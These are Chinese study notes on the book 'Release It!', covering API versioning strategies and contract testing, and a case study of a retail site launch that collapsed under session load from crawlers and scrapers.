> | **2** | **在 GET 上用 `Accept` 头表示期望的版本；在 PUT 和 POST 上用 `Content-Type` 头表示发出的版本。** 例如定义媒体类型 **`application/vnd.lendzit.loan-request.v1`** 和 **`.v2`**。**如果客户端未指定期望版本，它得到默认版本（第一个未被弃用的版本）** | **客户端可以在不改路由的情况下升级，因为存在数据库里的任何 URL 都会继续工作** | **光有 URL 已经不够了。像 `application/json` 和 `text/xml` 这样的通用媒体类型毫无帮助。客户端必须知道那些特殊媒体类型的存在，以及允许的媒体类型范围。有些框架对"基于媒体类型路由"的支持程度各异** |
> | **3** | **用一个应用专属的自定义头表示期望的版本**，例如定义 **`api-version`** | **完全的灵活性，而且它与媒体类型和 URL 正交（orthogonal）** | **你需要为你特定的框架写路由辅助代码。这个头又是一件必须与你的消费方共享的"秘密知识"** |
> | **4** | **只对 PUT 和 POST，在请求体里加一个字段表示目标版本** | **不需要路由。易于实现** | **不覆盖我们需要的所有情况** |

> [!tip] 作者的最终选择：URL
> **最终，我通常选择把某个东西放进 URL。有两点好处对我而言压过了缺点：**
> 1. **URL 本身就够了。客户端不需要除此之外的任何知识。**
> 2. **像缓存、代理、负载均衡器这样的中间设备不需要任何特殊的（读作：容易出错的）配置。**
>    **匹配 URL 模式是容易的，而且被运维里的每一个人所充分理解。而指定自定义头、或者让那些设备去解析媒体类型来决定把流量导向哪边，出错的可能性要大得多。**
>
> **当下一个 API 修订还伴随着一次语言或框架变更时，这一点对我尤其重要 —— 那种情况下我真的很想让新版本跑在一个独立的集群上。**

> [!warning] 提供方必须做的事
> 1. **无论你选哪种方案，作为提供方，你必须在一段时间内同时支持旧版本和新版本。当你铺开新版本时（当然是用零停机部署），两个版本应该并行运行。这让消费方可以在他们有能力的时候升级。**
> 2. **务必运行"在同一个实体上混合调用旧 API 版本和新 API 版本"的测试。你会经常发现：用新版本创建的实体，在通过旧 API 访问时会造成内部服务器错误。**
> 3. **如果你确实把版本放进了 URL，务必同时把所有路由都升版本。即使只有一个路由变了，也不要强迫你的消费方去记"哪个版本号对应你 API 的哪一部分"。**
>
> **一旦你的服务收到一个请求，它必须按照旧 API 或新 API 之一来处理它。我假设你不想为了处理 v2 请求就把全部 v1 代码完整复制一份。在内部，我们希望在仍能做出未来变更的前提下，尽可能减少代码重复。**
>
> **我的偏好是在 controller 里处理这件事：处理新 API 的方法直接走到业务逻辑的最新版本；处理旧 API 的方法被更新成 —— 在请求方向上把旧对象转换成当前的，在响应方向上把新对象转换成旧的。**

#### 14.2 Handle Others' Versions（p270）

> [!abstract] 一个残酷的现实
> **当接收请求或消息时，你的应用对格式没有任何控制权。没有，零，零，nada，zilch。**
> **无论一个服务的期望被定义得多么好，外面总有某个小丑会传给你一条伪造的消息。如果那条消息只是缺了一些必填字段，你就算走运了。**
>
> **同样的道理适用于向外部服务发出的调用。那个对端可以随时开始拒绝你的请求。毕竟，他们可能并不遵守我们刚才描述的那些安全规则，所以一次新的部署可能改变必填参数的集合，或施加新的约束。永远保持防御性（Always be defensive）。**

> [!note] 我们能得到的最低保障
> **假设一个消费方向 `/applications` 路由发一个 POST。POST 体表示请求人与贷款信息。接下来发生什么的细节取决于你的语言和框架：面向对象语言里，那些路由各连接到 controller 上的一个方法；函数式语言里，它们路由到闭合了某些状态的函数。无论如何，那个 POST 请求最终会被派发到一个带若干参数的函数。**
>
> **归根到底，那些参数是某种代表入向请求的数据对象。我们能在多大程度上期望这些数据对象在正确的字段里有正确的信息？**
> - **我们大约只能期望那些字段具有正确的语法类型（integer、string、date 等等），而且这只是在我们使用了自动映射库的情况下。**
> - **如果你必须处理裸 JSON，你连这个保证都没有。**
>   **（处理完裸 JSON 之后，务必洗手并清洁你的工作台面！）**

> [!warning] 真实场景：加了新字段，不代表有人会遵守
> **想象我们的贷款服务变得非常受欢迎，一些银行想参与进来。他们愿意为信用良好的借款人提供更好的利率，但只针对某些类别的贷款**（有一家银行特别想避开"龙卷风走廊（Tornado Alley）里的活动板房"）。**于是你加了几个字段：请求人数据增加了一个数值字段 `creditScore`；贷款数据增加了一个字段 `collateralCategory`，以及 `riskAdjustments` 列表的一个新允许值。听起来不错。**
>
> **下面是坏消息：一个调用方可能把这些新字段和值全部、部分、或者一个都不发给你。**
>
> **在极少数情况下，你也许可以就回一个 "bad request" 状态然后把它丢掉。但大多数时候，你的函数必须能够接受这些字段的任意组合。**
>
> > [!question] 几个必须回答的问题
> > - **如果贷款请求里包含了抵押品类别 —— 而且它写的是 "mobile home" —— 但 risk adjustments 列表缺失，你该怎么办？你没法告诉那家银行：这玩意儿在下一场大风里会不会被像沙丁鱼罐头一样掀开。**
> > - **又或者信用评分缺失呢？你还把这份申请发给你的金融合作伙伴吗？他们会去做一次信用评分查询，还是干脆给你抛一个错误？**
>
> **所有这些问题都需要答案。你在请求规范里放了一些新字段，但那并不意味着你可以假定有人会遵守它们。**

> [!tip] 契约测试：把一次"过度指定"的集成测试拆成两半
> **这些问题是我喜欢契约测试（contract testing）方式的又一个原因。**
>
> **集成测试里一个常见的失误是：想要过度指定（overspecify）对提供方的调用。如图所示，那种测试做得太多了：它设置一个请求、发出请求、然后基于原始请求里的数据对响应做断言。**
> **那验证的是"端到端回路此刻是怎么工作的"，但它既没有验证调用方正确遵守契约，也没有验证调用方能处理提供方被允许发送的任何响应。结果就是：提供方里某个新版本可能以一种"被允许但出乎意料"的方式改变响应，而消费方就会坏掉。**
>
> **在这种测试风格下，也很难诱使提供方给出错误响应。我们常常不得不求助于一些特殊标志位，意思是"当我给你这个参数时总是抛异常"。你心里清楚，迟早那些测试代码会进生产。**
>
> **我更喜欢一种"让每一方各自检查自己对规范的遵守情况"的测试风格：**（见第 273 页两张图）
>
> | 部分 | 内容 |
> |---|---|
> | **Request Side** | **只检查请求是否按照提供方的要求被创建出来**：Test Code → Set up request → Production Code（Call with parameters）→ Request → **Validate Request** |
> | **Response Side** | **只检查调用方是否准备好处理来自提供方的响应**：Test Code → Generate Fake Response → Production Code（Process response / Do Stuff and Things）→ **Validate Results** |
>
> **注意：这两部分都不调用外部服务。它们严格地是关于"我们的代码对契约的遵守程度"的测试。**
> **我们用显式的契约测试来确保提供方做它声称会做的事；把测试拆成这两部分，有助于隔离沟通中的故障点。它也让我们的代码更健壮，因为我们不再对另一方的行为做出无根据的假设。**

> [!warning] 永远保持犬儒（cynical）
> **一如既往，你的软件应该保持犬儒。即使你最信任的服务提供方声称他们每次都做零停机部署，也别忘了保护你自己的服务。**
> **自卫技术参见第 5 章 Stability Patterns（p91）。**

#### 14.3 Wrapping Up（p273）

> [!note] 小结与过渡到 Part IV
> **像我们软件与外部环境的许多交汇处一样，版本化天生是混乱的（inherently messy）。它将永远是一个复杂的话题。**
>
> **我推荐一种功利主义（utilitarian）的哲学：如果每个人都"全局思考、局部行动（think globally and act locally）"，你组织里的净痛苦是最小的。**
> **替代方案是：整个组织慢慢地陷入停滞，因为每一次单独的发布都被绑住，等待它的客户端做同步升级。**
>
> **在本章里，我们看到了如何处理我们自己的版本以帮助他人，以及如何防御我们自己免受消费方和提供方里版本变更的伤害。**
>
> **接下来我们看方程式的运维那一侧 —— 也就是：如何把透明性构建进我们的系统，以及当透明性揭示出"需要改变"时如何适应（adapt）。**

---

## Part IV — Solve Systemic Problems（p276）

> [!abstract] 第四部分主线
> 前三部分处理的是"如何造出一个能在生产里活下来的系统"。**最后一部分看的是系统性问题（systemic problems）：如何构建透明性，以及当透明性揭示出"需要改变"时，如何适应。**

### 第 15 章 Case Study: Trampled by Your Own Customers（p277）

> [!abstract] 案例背景
> **经过数年的工作，上线的日子终于到了。我在九个月前加入了这个巨大的团队（总共三百多人），帮助构建一家零售商的在线商店、内容管理、客户服务和订单处理系统的完整替代品。**
> **它被注定成为这家公司未来十年的骨干，而当我加入团队时，它已经晚了不止一年。**
>
> **在之前的九个月里，我一直处于 crunch mode：在办公桌上吃午饭、工作到深夜。明尼苏达的冬天即使在最好的时候也会考验你的灵魂 —— 黎明来得晚，黄昏落得早。我们好几个月没见过太阳。它常常感觉像一场无法逃脱的奥威尔式噩梦。我们 crunch 穿过了春天 —— 这里唯一值得活的季节。有一天晚上我在冬天里入睡，下一次我环顾四周时，意识到夏天已经到了。**
>
> **九个月之后，我仍然是"新人"之一。有些开发团队已经 crunch 了一年多。他们一周七天吃着客户送来的午餐和晚餐。即使在今天，他们中的一些人想起火鸡塔可（turkey tacos）时还会明显地发抖。**

#### 15.1 Countdown and Launch（p277）

> [!warning] 上线前的六个信号
> - **我们至少有过六个不同的"官方"上线日期。**
> - **三个月的负载测试和紧急代码变更。**
> - **两整套管理团队。**
> - **三个"所需用户负载水平"的目标（每一个都向下修订过）。**

> [!info] 上线仪式：那个"大红按钮"
> **市场营销团队 —— 其中许多人自从两年前最后一次需求收集会议之后就没再露面 —— 聚集在一间宏大的会议室里举行上线仪式，还有随后的香槟。**
> **那些把他们模糊、定义不清的梦想变成现实的技术人员，则围在一整面笔记本电脑和显示器墙边，那是我们搭建来观察站点健康状况的。**
>
> **上午 9 点，项目经理按下了那个大红按钮。**（**他真的有一个大红按钮，它连着隔壁房间的一颗 LED，那边有个技术人员在被投影到大屏幕上的浏览器上点 Reload。**）**新站点像魔法一样出现在那间宏大会议室的大屏幕上。**
> **我们躲在楼层另一边的巢穴里，听到了市场人员发出一阵巨大的欢呼。软木塞砰砰作响。新站点上线了，在生产里了。**

> [!note] 真正的技术机制（以及一点"烟雾与镜子"）
> **当然，真正的变更是由 CDN（内容分发网络）发起的。一次对其元数据的计划更新被设定在中部时间上午 9 点铺开到他们的网络。这个变更会在 CDN 的服务器网络上传播，大约需要八分钟才能在全球生效。**
> **我们预计从大约 9:05 开始会看到新服务器上的流量爬升。**（**会议室里的那个浏览器被配置为绕过 CDN、直接打站点，也就是 CDN 所谓的"源服务器（origin servers）"。市场人员并不是唯一懂得玩烟雾与镜子的人。**）
>
> **事实上，我们立刻就能看到新流量进入站点。**

> [!warning] 崩溃的时间线（真实数字）
> | 时间 | 活动会话数 |
> |---|---|
> | **9:05 a.m.** | **10,000 sessions** |
> | **9:10 a.m.** | **50,000+ sessions** |
> | **9:30 a.m.** | **250,000 sessions → 然后站点崩溃了** |
>
> **我们真的把"bang"放进了 "big bang" release 里。**

#### 15.2 Aiming for Quality Assurance（p278）

> [!abstract] 要理解站点为何崩得这么惨、这么快，我们必须简要回看那之前的三年。
> **很少能看到这样一个全新绿地（greenfield）项目 —— 这有很多正当理由。**
> - **首先，不存在"网站项目"这种东西。每一个网站项目其实都是一个带 HTML 界面的企业集成项目。大多数是在后端服务之上的一层 API。**
> - **这个项目处在单体式"web site"与商务套件的鼎盛时期。它做 100% 的服务端渲染。**

> [!question] 后端与前端一起开发，结果应该更干净、更好、更紧密地集成吧？
> **有可能发生，但它不会自动发生；它取决于 **康威定律**（Conway's law）。更常见的结果是：集成的双方最终都在瞄准一个移动靶。**

> [!info] Conway's Law（p279 边栏）
> **在 1968 年的一篇 Datamation 文章中，Melvin Conway 描述了一种社会现象：**
>
> > **"Organizations which design systems are constrained to produce designs whose structure are copies of the communication structures of these organizations."**
> > **（设计系统的组织，被约束着产出其结构是该组织沟通结构的副本的设计。）**
>
> **它有时被通俗地表述为："如果你有四个团队在做编译器，你会得到一个四遍的编译器。"**
>
> **虽然这听起来像一幅 Dilbert 漫画，但它实际上源自对软件设计中出现的某种动态的一次严肃、有说服力的分析。Conway 论证说：要在系统内或系统间构建一个接口，必须有两个人以某种方式就该接口的规范进行沟通。如果这种沟通没有发生，这个接口就无法被构建。**
>
> **注意 Conway 指的是组织的"沟通结构"。这通常与组织的正式结构并不相同。如果两个嵌入在不同部门的开发者能够直接沟通，那么那种沟通会被映射成系统内的一个或多个接口。**
>
> **此后我发现 **康威定律** 在两种模式下都有用：**
> - **规定性模式（proscriptive）**：**创造我希望软件体现的沟通结构**；
> - **描述性模式（descriptive）**：**映射软件的结构，以帮助理解组织真实的沟通结构。**

> [!warning] 一次性替换整个商务栈的技术风险
> **一次性替换整个商务栈也带来了相当多的技术风险。如果系统不是用稳定性模式构建的，它大概遵循的是一种典型的紧耦合架构。在这样的系统里，系统整体失效的概率是"任何一个组件失效"的联合概率。**
> **即使系统是用稳定性模式构建的（这一个就不是），一个全新的栈意味着没人能确定它在生产里会怎么跑。容量、稳定性、可控性、适应性 —— 全都是巨大的问号。**

> [!warning] 最要命的发现：一切都是为"通过测试"而构建的，不是为"在生产里运行"
> **在我在这个项目上的早期，我意识到开发团队构建的一切都是为了通过测试，而不是为了在生产里运行。**
> **在十五个应用和五百多个集成点上，每一个配置文件都是为集成测试环境写的。主机名、端口号、数据库口令：全都散落在数千个配置文件里。**
>
> **更糟的是，应用中的某些组件假定了 QA 的拓扑结构，而我们知道它与生产环境并不匹配。例如：**
> - **生产里会有 QA 中不存在的额外防火墙。**（**这是一个常见的"省小钱、花大钱（penny-wise, pound-foolish）"的决定：省下几千美元的网络设备钱，却在停机和失败的部署上花掉更多。**）
> - **在 QA 里有些应用只有一个实例，而在生产里会有几个集群实例。**
> - **在许多方面，测试环境也反映了关于系统架构的过时想法 —— 那些每个人"就是知道"在生产里会不一样的想法。**
>
> **然而，在测试环境里做变更的门槛足够高，以至于大多数开发团队选择忽略这些差异，而不是损失一到两周的日常构建-部署-测试循环。**

> [!note] 一个真实的配置治理过程
> 当我开始问生产配置的问题时，我以为那只是"找到那个已经搞明白这些问题的人"的问题。我问：
> - **"生产配置签在哪个源码控制仓库里？"**
> - **"谁能告诉我哪些属性在生产里需要被覆盖（override）？"**
>
> **有时候你问了问题却得不到答案，那意味着没人知道答案。但在另一些时候，那意味着没人想被人看到在回答这些问题。在这个项目上，两者都有。而且有时候你问了太多问题，你就会被指派去回答它们。**
>
> **我决定编译一份"看起来在生产里可能需要改变"的属性清单：主机名、端口号、URL、数据库连接参数、日志文件位置等等。然后我追着开发者要答案。**
> **一个名为 `host` 的属性是含糊的，尤其是当 QA 里的那台 host 上面跑了五个应用的时候。它可能意味着"我自己的主机名"、"被允许调用我的那台主机"，或者"我用来洗钱的那台主机"。在我能弄清它在生产里应该是什么之前，我必须先知道它是哪一个。**

> [!tip] 解法：加一层间接（indirection）
> **面对一个棘手的问题，我做了一个任何好开发者都会做的事：我加了一层间接。**
> **（尽管我当时在运维，但我职业生涯的大部分时间是开发者，所以我仍然倾向于用那种视角处理问题。）**
>
> **关键是创建一个 override 结构，让它与应用代码库保持分离。这些 override 被构造成：每一个在不同环境间变化的属性，恰好只存在于一个地方。这样每一次新发布都可以被部署，而不会覆盖生产配置。**
>
> **这些 override 还有一个好处：把生产数据库口令挡在 QA 环境（开发者可以访问）之外，也挡在源码控制系统（公司里任何人都可以访问）之外，从而保护了我们客户的隐私。**
>
> **在搭建生产环境的过程中，我无意中自愿去协助做负载测试了。**

#### 15.3 Load Testing（p281）

> [!abstract] 前提与目标
> **对于一个全新的、未经试验的系统，客户知道负载测试对一次成功上线至关重要。客户为负载测试预留了整整一个月 —— 比我见过的都长。在站点上线之前，市场部宣布它必须支持 25,000 个并发用户。**

> [!warning] "并发用户数"是一个误导性的容量度量
> **数"并发用户"是判断系统容量的一种误导性方式。如果 100% 的用户只是看一眼首页然后离开，你的容量会比"100% 的用户真的在买东西"时高得多得多。**
>
> **而且你根本无法测量"并发用户"。并不存在一个长期存在的连接，只有请求到达时的一系列离散脉冲。服务器收到这一串请求，通过某个标识符把它们串在一起 —— 这一串请求被标识为一个 session（会话）** —— **一个让应用编程更容易的抽象。**

> [!info] 建议复习原书图表：第 281 页 - Session 的时间结构
> **First Request → … → Last Request → Dead Time → Session Timeout**；其中 **Session Active** 覆盖到 Dead Time 结束，**Session Timeout** 在其后。
> 核心结论：**用户在 Dead Time 开始时就已经走了。服务器无法区分"一个再也不会点击的用户"和"一个只是还没点击的用户"，所以它施加一个超时 —— 会话在用户最后一次点击之后继续存活若干分钟。这意味着会话绝对保证比用户活得更久。**

> [!info] 建议复习原书图表：第 282 页 - 5 sessions / 2 users
> 同一时间轴上，**5 条 session 线其实只对应 2 个真实用户**。
> 核心结论：**当你看到所有活跃会话时，其中有一些注定会在下一次请求之前过期。活跃会话数是关于 Web 系统最重要的度量之一 —— 但别把它和"数用户"混为一谈。数会话会高估用户数。**

> [!tip] 三个月、每天十二小时的电话会议
> **要达到 25,000 个活跃会话的目标需要一番认真的工作。**
> **负载测试通常是一个相当"放手"的过程：你定义一份测试计划，创建一些脚本（或者让你的供应商创建脚本），配置好负载发生器和测试调度器，然后在凌晨时分发起一次测试运行。第二天测试结束后，你分析测试期间采集的所有数据。你分析结果、做一些代码或配置变更、然后安排下一次测试运行。**
>
> **我们知道我们需要快得多的周转速度。所以我们拉了一群人开电话会议：测试经理、一位来自负载测试服务的工程师、一位来自开发团队的架构师、一位盯着数据库使用的 DBA，以及我（监控和分析应用与服务器）。**
>
> **我们开了那个电话会议，每天十二小时，持续了接下来的三个月。**

> [!note] 负载测试既是艺术也是科学
> **复现真实的生产流量是不可能的，所以你用流量分析、经验和直觉来尽可能接近地模拟现实。你在更小的环境里跑，并希望各种伸缩因子都能对得上。**
> **流量分析给你的全是变量：浏览模式、每会话页面数、转化率、思考时间分布、连接速度、目录访问模式等等。经验和直觉帮你给不同的变量赋予重要性。**
>
> **我们认为思考时间、转化率、会话时长和目录访问是最重要的驱动因素。我们的第一版脚本提供了"grazers（浏览者）"、"searchers（搜索者）"和"buyers（购买者）"的混合：**
>
> | 脚本类型 | 占比 | 行为 | 成本 |
> |---|---|---|---|
> | **grazers / searchers** | **超过 90%** | **看首页 + 一个商品详情页** —— 代表那些几乎每天都来逛的捡便宜的人 | 低 |
> | **buyers** | **乐观地分配 4%** | **走完整个结账流程** | **在这个站点上（和大多数电商站点一样），结账是你能做的最昂贵的事情之一。它涉及外部集成（CCVS、地址规范化、库存检查、可售性检查），而且需要的页面数几乎比任何其他会话都多。一个结账的用户在一个会话里常常访问 12 个页面，而一个只是扫一眼就走的用户通常不超过 7 页。** |
>
> **我们相信我们的虚拟用户组合会比真实流量对系统稍微更苛刻一些。**

> [!warning] 第一次测试运行：只爬到 1,200 并发用户，站点就彻底锁死了
> **在第一次测试运行中，测试才爬升到 1,200 个并发用户，站点就完全锁死了。每一台应用服务器都必须重启。**
> **不知怎么地，我们需要把容量提升二十倍。**

> [!info] 三个月的真实经历（含两个离奇插曲）
> - **一个难忘的晚上**：**来自负载测试供应商的那位工程师，看到他负载农场里所有 Windows 机器开始下载并安装某个软件 —— 那些机器在我们正用它们产生负载的电话会议期间正被黑！**
> - **另一次**：**看起来我们撞到了一个带宽上限。果不其然，某位 AT&T 工程师注意到有一个特定子网使用了"过多"带宽，于是他给那条正在产生我们 80% 负载的链路设了上限。**
>
> **但除了这些坑洼和陷阱之外，我们也对站点做了巨大的改进。每一天我们都发现新的瓶颈和容量限制。我们能在一天之内把配置变更周转完。代码变更花的时间长一点，但也能在两三天内周转完。我们甚至在一周之内完成了几项重大的架构变更。**
>
> **这段"提前预览生产运营"的经历，也给了我们机会去创建那些很快被证明至关重要的脚本、工具和报表。**

> [!tip] 三个月后的成果（真实数字）
> | 指标 | 数值 |
> |---|---|
> | 测试周期 | **3 个月** |
> | 新应用构建数 | **60+** |
> | 容量提升 | **十倍（tenfold）** |
> | 可承受 | **12,000 个活跃会话** |
> | 估算对应 | **约 10,000 名同时在线客户** |
> | 超过 12,000 会话时的表现 | **不再崩溃，但确实变得有点"flaky"** |
>
> **在这三个月里，市场部也重新评估了他们的上线目标。他们决定：宁可要一个慢的站点，也不要一个没有的站点。他们不再要求 25,000 并发用户，而是认为上线时（在一年中清淡的时段）12,000 个会话就足够了。每个人都预期我们在假日季之前还需要做重大改进。**

#### 15.4 Murder by the Masses（p284）

> [!question] 那么，在做了那么多负载测试之后，上线那天到底发生了什么？站点怎么会崩得这么惨、这么快？
> **我们的第一个想法是：市场部的需求估算差得太远了。也许客户为这个新站点积攒了期待。这个理论很快就死了 —— 因为我们发现客户从来没被告知上线日期。**
> **也许是某种配置错误，或者生产与测试环境之间的不匹配？**

> [!abstract] 真凶：会话数
> **会话计数几乎直接把我们引到了问题上。是会话的数量杀死了站点。**
> **会话是每个应用服务器的阿喀琉斯之踵（Achilles' heel）。每个会话都消耗资源，主要是 RAM。**
> **由于启用了会话复制（session replication，确实启用了），每个会话在每个页面请求之后都会被序列化并传输到一台会话备份服务器。这意味着会话在消耗 RAM、CPU 和网络带宽。**
>
> **那么，所有这些会话是从哪里来的？**

> [!warning] 最大的问题：噪音（noise）
> **最终我们意识到，噪音是我们最大的问题。**
> **我们所有的负载测试都是用脚本做的，那些脚本模仿带真实浏览器的真实用户。它们从一个页面走到另一个被链接的页面。所有脚本都用 cookie 来跟踪会话。它们对系统很有礼貌。**
> **而事实上，真实世界可以是粗鲁的、粗暴的、下流的（rude, crude, and vile）。**

> [!info] 三类真实世界的"噪音源"
>
> **1. 搜索引擎（search engines）**
> - **搜索引擎驱动了大约 40% 的站点访问。**
> - **不幸的是，在切换那一天，它们把客户导向了旧式 URL。而 Web 服务器被配置为把所有 `.html` 请求发给应用服务器**（因为应用服务器有追踪和报告会话的能力）。**这意味着每一个来自搜索引擎的客户都必然会在应用服务器上创建一个会话 —— 仅仅为了吐出一个 404 页面。**
> - **搜索引擎注意到了站点上的变化，于是它们开始重新抓取它们缓存的所有页面。那为 404 流量制造了大量会话。**
>   **（这只是"不要抛弃你的旧 URL 结构"的原因之一。另一个好理由是：人们会把链接放进评论、博客和社交媒体。当那些链接一次性全部断掉时，真的很糟。）**
>   **那天我们损失了大量 SEO 权重（SEO juice）。**
> - **另一个大问题是搜索引擎爬取新页面：我们发现有一个搜索引擎每秒创建多达十个会话。**
>   **那源于一条应用安全团队的强制要求：避免使用会话 cookie，只用查询参数承载会话 ID。**（**回看第 218 页 Broken Authentication and Session Management，提醒一下为什么那是个糟糕的决定。**）
>
> **2. 抓取器与比价机器人（scrapers and shopbots）**
> - **我们发现了将近一打高流量的页面抓取器。这些行为不端的机器人中有许多是用于竞争分析的行业专用搜索引擎。**
> - **其中有些在隐藏来源方面非常聪明：有一个特别地会从各种小型子网发出页面请求，以掩盖它们全都源自同一个来源这一事实。事实上，即使是来自同一个 IP 地址的连续请求，也会使用不同的 user-agent 字符串来掩盖它们的真实来源。**
> - **你可以忘掉 robots.txt 了。首先，我们没有。其次，那些比价机器人的伪装行为意味着即使我们有，它们也绝不会遵守。**
> - **不过，美国互联网号码注册局（ARIN）仍然能把那些源 IP 地址识别为属于同一个实体。**
>   **这些商业抓取器其实在卖一种订阅服务：一家想跟踪竞争对手价格的零售商，可以订阅其中某家机构的报告，它会提供一份关于竞争对手商品和价格的每周或每日报告。**
>   **这就是为什么有些站点在你把商品放进购物车之前不会给你显示促销价。**
>   **当然，这些抓取器没有一个正确处理 cookie，所以它们每一个都在制造额外的会话。**
>
> **3. "随机怪东西"（random weird stuff）**
> - **例如：一台海军基地里的计算机会以一次正常的浏览会话出现，然后在最后一次合法页面请求之后大约十五分钟，我们看到最后一个 URL 被一遍又一遍地请求。又是更多会话。**
> - **我们从来没搞清楚那是为什么。我们只是把它封了。失去那一个客户总好过失去所有其他客户。**

#### 15.5 The Testing Gap（p285）

> [!abstract] 尽管有那样庞大的负载测试投入，系统在面对真实世界时还是崩溃了。我们的测试里缺了两样东西。

> [!warning] 缺失之一：我们按照"应用本该被如何使用"的方式去测试它
> **测试脚本会请求一个 URL，等待响应，然后请求响应页面上存在的另一个 URL。没有一个负载测试脚本尝试过：在不使用 cookie 的情况下，每秒打同一个 URL 一百次。**
> **如果它们试过，我们大概会把那个测试称为"不现实的"并忽略掉服务器崩溃这件事。由于站点只用 cookie 做会话跟踪、不做 URL 重写，我们所有的负载测试脚本都用 cookie。**
>
> **简而言之：所有测试脚本都遵守规则。这就像一个只会按正确顺序点击按钮的应用测试员。**
>
> **测试员其实更像那个时不时会在 Twitter 上流传的笑话：**
> > **"测试员走进一家酒吧。点了一杯啤酒。点了 0 杯啤酒。点了 99999 杯啤酒。点了一只蜥蜴。点了 -1 杯啤酒。点了一份 sfdeljknesv。"**
>
> **如果你告诉测试员穿过应用的"happy path"，那会是他们最后才做的事。负载测试也应该是一样。加入噪音，制造混乱（Add noise, create chaos）。**
> **噪音和混乱可能只会放掉你的一部分容量，但它也可能把你的系统搞垮。**

> [!warning] 缺失之二：应用开发者没有内建那些能切断坏情况的安全装置
> **当出问题时，应用会持续把线程送进危险区。就像雾天高速公路上的一场车祸，新的请求线程只会堆积到那些已经坏掉或挂起的线程上面。**
>
> **我们从负载测试的第一天就看到了这一点，但我们不理解其中的意义。我们以为那是测试方法学的问题，而不是系统"从侮辱中恢复"的能力上的严重缺陷。**

#### 15.6 Aftermath（p286）

> [!abstract] 上线之后几天和几周里那场严峻的行军，产生了令人印象深刻的改进。

> [!tip] CDN 边缘脚本提供的三项关键能力（一天之内加上）
> **CDN 的工程师为他们上线前的"偷跑预览"错误做了弥补。在一天之内，他们用边缘服务器脚本帮助站点屏蔽了一些最恶劣的冒犯者。他们加了一个网关页面，提供三项关键能力：**
>
> | # | 能力 | 细节 |
> |---|---|---|
> | **1** | **cookie 检测** | **如果请求方没有正确处理 cookie，该页面会把浏览器重定向到一个单独的页面，解释如何启用 cookie** |
> | **2** | **节流阀（throttle）** | **我们可以设置一个节流阀来决定允许多大比例的新会话。如果把它设为 25%，那么对这个网关页面的请求中只有 25% 会真正服务首页；其余请求会收到一条措辞礼貌的消息，请他们稍后再来。** |
> | **3** | **封禁特定 IP** | **每当我们观察到某个比价机器人或请求洪水，就把它加进封禁列表。** |
>
> **在接下来的三周里，我们有一位工程师时刻盯着会话计数，随时准备在流量看起来失控时拉回节流阀。**
> **如果服务器完全过载，要花将近一个小时才能恢复服务页面 —— 所以必须用节流阀来防止它们被压到饱和。到第三周，我们已能把节流阀整天保持在 100%。**

> [!note] 为什么交给 CDN 而不是写进应用？
> **所有这些事情本来都可以作为应用的一部分来做，但在上线后那场疯狂的忙乱中，让 CDN 替我们处理更容易、更快。而我们自己还有一整套快速变更要推进。**

> [!warning] 首页：一个没有个人化却付出个人化代价的页面
> **首页是完全动态生成的 —— 从下拉分类菜单的 JavaScript，到商品详情，甚至到页面底部那个"使用条款"的链接。**
> **这个应用平台的一个关键卖点是个人化（personalization）。市场部对那个特性极其热衷，但还没决定怎么用它。所以这个每天被生成和提供五百万次的首页，每一次被提供出来都完全一模一样。甚至连 A/B 测试都没有。**
>
> | 数字 | 含义 |
> |---|---|
> | **5,000,000 次/天** | 首页被生成和服务的次数 |
> | **1,000+ 次数据库事务** | 构建这个页面所需（**即使数据已经在内存里被缓存，由于平台的工作方式，仍然会创建一个事务**） |
> | **80+ 个分类** | 那些带漂亮悬停效果的下拉菜单需要遍历的分类数 |
>
> **流量分析还显示：每天有相当比例的访问只是打主页面。其中大多数并没有出示身份 cookie，所以个人化根本不可能。**
> **然而，只要应用服务器参与发送首页，它就要花时间，并且会创建一个在接下来三十分钟里占用内存的会话。**
> **所以我们很快建了一些脚本，生成首页的一份静态副本，并对任何未识别的客户提供那份静态页。**

> [!note] 法务手段：为什么电商站点都有那些"法律条款"
> **你看过大多数商务站点上贴的那些法律条件吗？它们写着很棒的话，比如"浏览本页面即表示你已经同意以下条件……"。**
> **事实证明，那些条件之所以存在，是有一个理由的：当零售商发现一个屏幕抓取器或比价机器人时，他们可以把律师派去对付那个冒犯方。**
> **在最初那几天里，我们让法务团队忙个不停。每当我们识别出又一批来抓取内容或价格的非法机器人，律师们就会发出停止侵害通知（cease-and-desist notices）；大多数时候那些机器人会停下来 —— 但它们从不会离开太久。**

> [!warning] 会话 failover 机制：一个被我们自己搞坏的东西
> **这个特定应用服务器的会话 failover 机制基于序列化。用户的会话保持绑定到原始服务器实例，所以所有新请求都回到那个已经在内存里有用户会话的实例。在每一个页面请求之后，用户的会话被序列化并通过线路发送到一台"会话备份服务器"。会话备份服务器把这些会话保存在内存里。**
> **如果用户原来的实例挂了 —— 无论有意还是无意 —— 下一个请求会被导向一个新实例，由负载管理器选择。那个新实例随后尝试从会话备份服务器加载用户的会话。**
>
> **正常情况下，会话只包含很小的数据，通常只是一些键，比如用户的 ID、她的购物车 ID，也许还有一点关于她当前搜索的信息。**
> **把整个购物车以序列化形式放进会话、或者把用户上一次搜索结果的全部内容放进会话，都不是个好主意。**
>
> **悲哀的是，我们在会话里发现的恰恰就是那些东西 —— 不仅是整个购物车，还有用户上一次关键词搜索的多达 500 条结果。我们别无选择，只能关掉会话 failover。**

> [!abstract] 所有这些快速响应行动共享的一些共同主题
> **第一：没有什么比一个临时修复更永久（nothing is as permanent as a temporary fix）。这些措施大多数保留了多年。**（**其中最长的一项 —— 滚动重启（rolling restarts）—— 持续了十年，并且经历了团队超过 100% 的人员更替还在继续。**）
>
> **第二：它们全都花费了巨额金钱，主要是以损失的收入的形式。** 具体来说：
> - **被节流阀挡在站点外的客户，下单的可能性更低。**（至少是在这个站点上。）
> - **没有会话 failover，任何正在结账中途的用户，在那个实例挂掉时都无法完成。他们不会得到订单确认页，而是会被送回购物车页面。大多数在结账流程中途被送回购物车页面的客户，就直接走了。换作是你，不也会吗？**
> - **静态首页让个人化变得困难 —— 尽管那本来是整个重构项目的最初目标之一。**
> - **把应用服务器硬件翻倍的直接的代价是显而易见的，但它还带来了人力和许可证上的额外运维成本。**
> - **最后，还有机会成本：接下来的一年都花在补救项目上，而不是推出新的、能产生收入的功能。**

> [!warning] 最糟糕的一点：这些损失没有一样是必要的
> **站点上线两年之后，它能在更少的、同样原始型号的服务器上处理四倍以上的负载。软件已经改进了那么多。**
> **如果站点当初是按它现在的样子构建的，工程师们本来可以加入市场部的派对、砰砰开几瓶香槟，而不是砰砰烧断保险丝（popping fuses）。**

---

